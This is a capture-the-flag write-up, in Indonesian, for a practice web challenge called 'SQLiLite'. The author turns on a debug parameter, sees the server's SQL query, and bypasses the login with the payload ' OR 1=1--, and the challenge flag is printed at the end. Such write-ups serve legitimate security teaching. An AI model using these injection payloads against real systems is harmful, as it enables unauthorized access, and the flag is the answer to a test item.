# SQLiLite

> **Description**: Can you login to this website?

## Overview

| Property       | Detail                                                                                 |
| -------------- | -------------------------------------------------------------------------------------- |
| Author         | Mubarak Mikai                                                                         |
| Year           | 2022                                                                                   |
| Category       | `Web Exploitation`                                                                     |
| Difficulty     | Medium                                                                                 |
| Challenge link | [Click me](https://learn.cylabacademy.org/library/304?page=1&workspace=true&search=sql) |

## Analysis
Website mempunyai halaman login sebagai berikut yang memiliki input `username:password`

![1](./images/Screenshot_2026-12-10_14-15-29.png)

Lalu, saya mencoba login menggunakan kredensial berikut:

```text
username=botnet
password=123
```

Dan saya set `debug=0` menjadi  `debug=1`

![2](./images/Screenshot_2026-12-10_14-23-25.png)

Setelah itu server meresponse dan mengembalikan Query SQL

![3](./images/Screenshot_2026-12-10_14-24-45.png)

Lalu, saya mencoba tes SQLI sebagai berikut:

```text
username=botnet&password='--'&debug=1
```

hasilnya backend tidak memvalidasi inputnya dan tetap diproses

## Exploitation

Saya gunakan payload berikut

```text
username=botnet&password='OR 1=1--'&debug=1
```

Selanjutnya, teruskan request ke server

![4](./images/Screenshot_2026-12-10_14-29-32.png)

![5](./images/Screenshot_2026-12-10_14-30-06.png)

**Flag**: academy{L00k5_l1k3_y0u_solv3d_it_8fcb45de}